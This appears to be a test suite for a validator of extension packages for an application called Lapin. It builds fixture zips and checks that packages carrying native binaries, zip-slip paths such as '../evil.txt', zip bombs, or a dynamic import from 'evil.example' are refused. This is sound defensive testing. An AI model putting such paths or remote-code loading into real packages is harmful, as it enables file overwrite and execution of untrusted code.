// An extension module's package (lapinext.mjs): fixture packages made here, a good one and each kind of bad one. npm test
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { deflateRawSync } from 'node:zlib';
import { checkLapinext, crc32, cssProblems, filesList, jsProblems, lapinextProblems, managedProblem, readZip } from './lapinext.mjs';
import { MAX_PACKAGE, UI_LANGUAGES, validateManifest } from './lib.mjs';

// ------------------------------------------------------------ fixtures

/** A zip of entries [name, bytes, { method, unix mode, declared size }], as any zip tool writes one (no zip64). */
function zip(entries) {
  const locals = [], central = [];
  let offset = 0;
  for (const [name, data, o = {}] of entries) {
    const n = Buffer.from(name, 'utf8'), raw = Buffer.from(data);
    const method = o.method ?? (raw.length > 64 ? 8 : 0);
    const body = method === 8 ? deflateRawSync(raw) : raw;
    const crc = o.crc ?? crc32(raw), usize = o.usize ?? raw.length, flags = o.flags ?? 0x800;
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(flags, 6); lh.writeUInt16LE(method, 8);
    lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(body.length, 18); lh.writeUInt32LE(usize, 22); lh.writeUInt16LE(n.length, 26);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE((3 << 8) | 20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(flags, 8); ch.writeUInt16LE(method, 10);
    ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(body.length, 20); ch.writeUInt32LE(usize, 24); ch.writeUInt16LE(n.length, 28);
    ch.writeUInt32LE(((o.mode ?? (name.endsWith('/') ? 0o040755 : 0o100644)) << 16) >>> 0, 38); ch.writeUInt32LE(offset, 42);
    locals.push(lh, n, body); central.push(ch, n);
    offset += 30 + n.length + body.length;
  }
  const cd = Buffer.concat(central), end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(entries.length, 8); end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, end]);
}

/** A PE file as the C# compiler writes one for any CPU: PE32, i386, a CLI header with the IL-only flag. Changed where a test says. */
function pe({ machine = 0x14c, magic = 0x10b, clr = true, flags = 0x1, r2r = false } = {}) {
  const b = Buffer.alloc(0x400);
  b.write('MZ', 0, 'latin1'); b.writeUInt32LE(0x80, 0x3c); b.writeUInt32BE(0x50450000, 0x80);
  const coff = 0x84, optSize = magic === 0x10b ? 224 : 240;
  b.writeUInt16LE(machine, coff); b.writeUInt16LE(1, coff + 2); b.writeUInt16LE(optSize, coff + 16); b.writeUInt16LE(0x2102, coff + 18);
  const opt = 0x98;
  b.writeUInt16LE(magic, opt);
  b.writeUInt32LE(16, opt + (magic === 0x10b ? 92 : 108));
  const dirs = opt + (magic === 0x10b ? 96 : 112);
  if (clr) { b.writeUInt32LE(0x2008, dirs + 14 * 8); b.writeUInt32LE(72, dirs + 14 * 8 + 4); }
  const sec = opt + optSize;
  b.write('.text', sec, 'latin1'); b.writeUInt32LE(0x200, sec + 8); b.writeUInt32LE(0x2000, sec + 12); b.writeUInt32LE(0x200, sec + 16); b.writeUInt32LE(0x200, sec + 20);
  const cor = 0x208;
  b.writeUInt32LE(72, cor); b.writeUInt16LE(2, cor + 4); b.writeUInt16LE(5, cor + 6); b.writeUInt32LE(flags, cor + 16);
  if (r2r) { b.writeUInt32LE(0x2100, cor + 64); b.writeUInt32LE(64, cor + 68); }
  return b;
}

const ID = 'ro.ciuntucbimstudio.test-module';
const manifest = (over = {}) => ({
  schema: 1, id: ID, name: 'Test module', summary: 'A module for the tests.', version: '1.0.0',
  author: { name: 'Ciuntuc BIM Studio', github: 'Ciuntuc-BIM-Studio' }, license: 'LicenseRef-TestModule', lapin: '>=0.1.2000', kind: 'module',
  permissions: ['full', 'model.write'], requires: ['planning'],
  engine: { assembly: 'Lapin.TestModule.dll' }, contract: '1.x', ui: { css: true }, sdk: '1.0', eula: { file: 'EULA.txt', version: '1' },
  contents: { file: 'test-module-1.0.0.lapinext' },
  package: { url: 'https://github.com/Ciuntuc-BIM-Studio/test-module/releases/download/v1.0.0/test-module-1.0.0.lapinext', sha256: 'a'.repeat(64), size: 1 },
  ...over,
});
const text = (s) => Buffer.from(s, 'utf8');
const json = (o) => text(JSON.stringify(o, null, 2));

/** The files of a good package for a manifest; `edit` changes them before FILES.sha256 is written (unless `list` is given). */
function files(m = manifest(), edit = () => {}) {
  const f = new Map();
  const { package: _p, ...inner } = m;
  f.set('manifest.json', json(inner));
  if (m.engine) {
    f.set('module.json', json({ id: 'test-module', name: 'Test module', assembly: m.engine.assembly, contract: m.contract, requires: { planning: '^1' } }));
    f.set(`engine/${m.engine.assembly}`, pe());
    f.set('engine/Some.Dependency.dll', pe());
    f.set('engine/Lapin.TestModule.pdb', Buffer.concat([text('BSJB'), Buffer.alloc(60)]));
  }
  if (m.ui) {
    f.set('ui/plugin.js', text('const { react: React } = globalThis.__lapin.libs;\nexport default { id: "test-module", ribbon: [] };\n'));
    if (m.ui.css) f.set('ui/plugin.css', text('/* .not-ours { } */\n.test-module-pane { color: var(--fg); }\n@media (max-width: 600px) { .test-module-pane .test-module-row, .test-module { display: none; } }\n@keyframes test-module-spin { from { opacity: 0 } 50.5% { opacity: 1 } }\n'));
    for (const l of UI_LANGUAGES) f.set(`ui/i18n/${l}.json`, json({ phrases: { 'Location-based schedule': `LBS (${l})` }, patterns: [['^(\\d+) units$', '{1} u']] }));
  }
  f.set('LICENSE.txt', text('LicenseRef-TestModule: placeholder licence text for the tests.\n'));
  if (m.eula) f.set(m.eula.file, text('Placeholder EULA for the tests.\n'));
  edit(f);
  if (!f.has('FILES.sha256')) f.set('FILES.sha256', text(filesList(f)));
  return f;
}
const pack = (f, opts = {}) => zip([...f].map(([n, d]) => [n, d, opts[n]]));
const problems = (bytes, m = manifest()) => lapinextProblems(bytes, m).join(' | ');

// ------------------------------------------------------------ tests

test('the zip reader: CRC-32 of the standard check value, a good zip read back', () => {
  assert.equal(crc32(text('123456789')), 0xcbf43926);
  const z = readZip(zip([['a.txt', text('hello')], ['engine/', Buffer.alloc(0)], ['engine/b.bin', Buffer.alloc(500, 7)]]));
  assert.deepEqual([...z.keys()], ['a.txt', 'engine/b.bin']);
  assert.equal(z.get('engine/b.bin').length, 500);
});

test('a good package passes, with an engine half, an interface half, or both', () => {
  const m = manifest();
  assert.deepEqual(validateManifest(m), []);
  assert.deepEqual(lapinextProblems(pack(files(m)), m), []);
  assert.deepEqual(checkLapinext(pack(files(m)), m), ['engine Lapin.TestModule.dll (+1 dll), contract 1.x', `interface, sdk 1.0, ${UI_LANGUAGES.length} phrase tables`]);
  const engineOnly = manifest({ ui: undefined, sdk: undefined, eula: undefined });
  assert.deepEqual(lapinextProblems(pack(files(engineOnly)), engineOnly), []);
  const uiOnly = manifest({ engine: undefined, contract: undefined, ui: {} });
  assert.deepEqual(lapinextProblems(pack(files(uiOnly)), uiOnly), []);
});

test('native code is refused, whatever its name or place', () => {
  const macho = Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 7, 0, 0, 1]);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/libfoo.dylib', macho)))), /engine\/libfoo.dylib: a native library[\s\S]*Mach-O/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/libfoo.so', Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1]))))), /libfoo.so: a native library[\s\S]*ELF/);
  // A Mach-O named as an assembly, or as the licence: refused by its bytes.
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/Hidden.dll', macho)))), /engine\/Hidden.dll is a Mach-O binary/);
  assert.match(problems(pack(files(undefined, (f) => f.set('LICENSE.txt', Buffer.concat([macho, text('x')]))))), /LICENSE.txt is a Mach-O binary/);
  // .dll files that are not managed, any CPU, IL only.
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/Native.dll', pe({ clr: false }))))), /Native.dll is a native library \(no CLI header\)/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/Mixed.dll', pe({ flags: 0 }))))), /Mixed.dll is a mixed-mode assembly/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/X86.dll', pe({ flags: 0x3 }))))), /X86.dll is a 32-bit-only assembly/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/X64.dll', pe({ machine: 0x8664, magic: 0x20b }))))), /X64.dll is built for one processor/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/R2R.dll', pe({ r2r: true }))))), /R2R.dll is precompiled native code/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/Junk.dll', text('not a dll'))))), /Junk.dll is not a PE file/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/i18n/ro.json', pe())))), /ui\/i18n\/ro.json is a Windows executable/);
  assert.equal(managedProblem(pe()), null);
});

test('paths outside the package (zip slip), links and duplicates are refused', () => {
  for (const bad of ['../evil.txt', 'engine/../../evil.dll', '/etc/evil', 'engine\\evil.dll', 'C:/evil.txt', './x']) {
    assert.match(problems(pack(files(undefined, (f) => f.set(bad, text('x'))))), /points outside the package \(zip slip\)/, bad);
  }
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/a b.dll', pe())))), /not an allowed name/);
  assert.match(problems(pack(files(), { 'LICENSE.txt': { mode: 0o120777 } })), /LICENSE.txt is a symbolic link/);
  const f = files();
  const twice = zip([...[...f].map(([n, d]) => [n, d]), ['license.TXT', text('again')]]);
  assert.match(problems(twice), /license.TXT is in the package twice/);
  assert.match(problems(pack(files(), { 'LICENSE.txt': { flags: 0x801 } })), /LICENSE.txt is encrypted/);
});

test('every file is listed in FILES.sha256 with its hash and size, and nothing else', () => {
  const wrong = files(undefined, (f) => { f.set('FILES.sha256', text(filesList(f).replace(/^[0-9a-f]{64}( \d+ LICENSE.txt)$/m, `${'0'.repeat(64)}$1`))); });
  assert.match(problems(pack(wrong)), /LICENSE.txt: its SHA-256 is not the one FILES.sha256 says/);
  const size = files(undefined, (f) => { f.set('FILES.sha256', text(filesList(f).replace(/^([0-9a-f]{64}) \d+ LICENSE.txt$/m, '$1 3 LICENSE.txt'))); });
  assert.match(problems(pack(size)), /LICENSE.txt is \d+ bytes, FILES.sha256 says 3/);
  // A file added after FILES.sha256 was written: in the layout, but not listed.
  const added = files();
  added.set('engine/Extra.dll', pe());
  assert.match(problems(pack(added)), /engine\/Extra.dll is not listed in FILES.sha256/);
  const ghost = files(undefined, (f) => { f.set('FILES.sha256', text(`${filesList(f)}${'1'.repeat(64)} 5 engine/Ghost.dll\n`)); });
  assert.match(problems(pack(ghost)), /lists engine\/Ghost.dll, which is not in the package/);
  const bad = files(undefined, (f) => { f.set('FILES.sha256', text(`${filesList(f)}not a line\n`)); });
  assert.match(problems(pack(bad)), /is not "<sha256> <size> <path>"/);
  const none = files(undefined, (f) => f.set('FILES.sha256', Buffer.alloc(0)));
  none.delete('FILES.sha256');
  assert.match(problems(pack(none)), /FILES.sha256 is missing/);
});

test('the licence, the EULA, the manifest and module.json are there and agree', () => {
  assert.match(problems(pack(files(undefined, (f) => f.delete('LICENSE.txt')))), /LICENSE.txt is missing/);
  assert.match(problems(pack(files(undefined, (f) => f.set('LICENSE.txt', text('  \n'))))), /LICENSE.txt is empty/);
  assert.match(problems(pack(files(undefined, (f) => f.delete('EULA.txt')))), /EULA.txt is missing/);
  assert.match(problems(pack(files(undefined, (f) => f.set('manifest.json', json({ ...JSON.parse(f.get('manifest.json')), version: '9.9.9' }))))), /manifest.json is not the catalogue's manifest/);
  assert.match(problems(pack(files(undefined, (f) => f.set('module.json', json({ id: 'planning', name: 'x', assembly: 'Lapin.TestModule.dll', contract: '1.x' }))))), /module.json's id is "planning"; it must be "test-module"/);
  assert.match(problems(pack(files(undefined, (f) => f.set('module.json', json({ id: 'test-module', name: 'x', assembly: 'Other.dll', contract: '2.x' }))))), /assembly is "Other.dll"[\s\S]*contract must be the manifest's/);
  assert.match(problems(pack(files(undefined, (f) => f.delete('engine/Lapin.TestModule.dll')))), /engine\/Lapin.TestModule.dll is missing/);
  const uiOnly = manifest({ engine: undefined, contract: undefined, ui: {} });
  assert.match(problems(pack(files(uiOnly, (f) => f.set('module.json', json({ id: 'test-module' })))), uiOnly), /module.json goes with an engine half/);
});

test('files outside the layout are refused', () => {
  assert.match(problems(pack(files(undefined, (f) => f.set('notes.txt', text('x'))))), /notes.txt: not in the layout/);
  assert.match(problems(pack(files(undefined, (f) => f.set('engine/sub/X.dll', pe())))), /engine\/sub\/X.dll: not in the layout/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/chunk-1.js', text('x'))))), /ui\/chunk-1.js: not in the layout/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/i18n/en.json', json({ phrases: {} }))))), /ui\/i18n\/en.json: not in the layout/);
  const noCss = manifest({ ui: {} });
  assert.match(problems(pack(files(noCss, (f) => f.set('ui/plugin.css', text('.test-module{}')))), noCss), /ui\/plugin.css is there but the manifest says no css/);
});

test('the plug-in: one file importing nothing, its CSS its own, a phrase table per language', () => {
  assert.match(problems(pack(files(undefined, (f) => f.delete('ui/plugin.js')))), /ui\/plugin.js is missing/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/plugin.js', text('import{useState as a}from"react";export default {}')))) ), /imports a module/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/plugin.js', text('const x = await import("https://evil.example/x.js");')))) ), /loads code at run time/);
  assert.deepEqual(jsProblems('const s = "imported"; export default { important: 1 };'), []);
  assert.match(problems(pack(files(undefined, (f) => f.delete('ui/i18n/th.json')))), /ui\/i18n\/th.json is missing: the phrase table for th/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/i18n/ro.json', json({ phrases: { a: 1 } }))))), /ui\/i18n\/ro.json must be/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/i18n/ro.json', json({ phrases: {}, patterns: [['(', 'x']] }))))), /ui\/i18n\/ro.json must be/);
  assert.deepEqual(cssProblems('.test-module-a:hover > .test-module-b::after, .test-module[data-x=".y"] { color: red; }', 'test-module'), []);
  assert.match(cssProblems('.ribbon { display: none }', 'test-module').join(), /\.ribbon does not start with test-module-/);
  assert.match(cssProblems('body, .test-module-a { margin: 0 }', 'test-module').join(), /"body" names no class of its own/);
  assert.match(cssProblems('@media print { .test-module-a, .other { x: y } }', 'test-module').join(), /\.other does not start/);
  assert.match(cssProblems('.test-modulex { }', 'test-module').join(), /\.test-modulex does not start/);
  assert.match(cssProblems('@import url("https://x/y.css"); .test-module {}', 'test-module').join(), /imports another style sheet/);
  assert.match(problems(pack(files(undefined, (f) => f.set('ui/plugin.css', text('* { color: red }'))))), /names no class of its own/);
});

test('size limits: the package, what it unpacks to, an entry that inflates beyond what it declares', () => {
  const big = Buffer.alloc(MAX_PACKAGE + 1);
  assert.match(problems(big), /more than an extension may be/);
  // A zip bomb: declared sizes beyond the limit are refused before anything is inflated.
  const f = files();
  assert.match(lapinextProblems(pack(f), manifest(), { maxUnpacked: 1000 }).join(), /unpacks to more than 1000 bytes/);
  assert.match(problems(pack(f, { 'ui/plugin.js': { usize: 10 } })), /ui\/plugin.js: it does not inflate to the size it declares/);
  assert.match(problems(pack(f, { 'LICENSE.txt': { method: 0, usize: 3 } })), /LICENSE.txt: its stored size does not match/);
  assert.match(problems(pack(f, { 'LICENSE.txt': { crc: 1 } })), /LICENSE.txt: its CRC-32 does not match/);
  assert.match(problems(Buffer.from('not a zip at all, just text that is long enough')), /not a zip/);
  assert.match(lapinextProblems(pack(f), manifest(), { maxEntries: 3 }).join(), /entries, more than 3/);
});
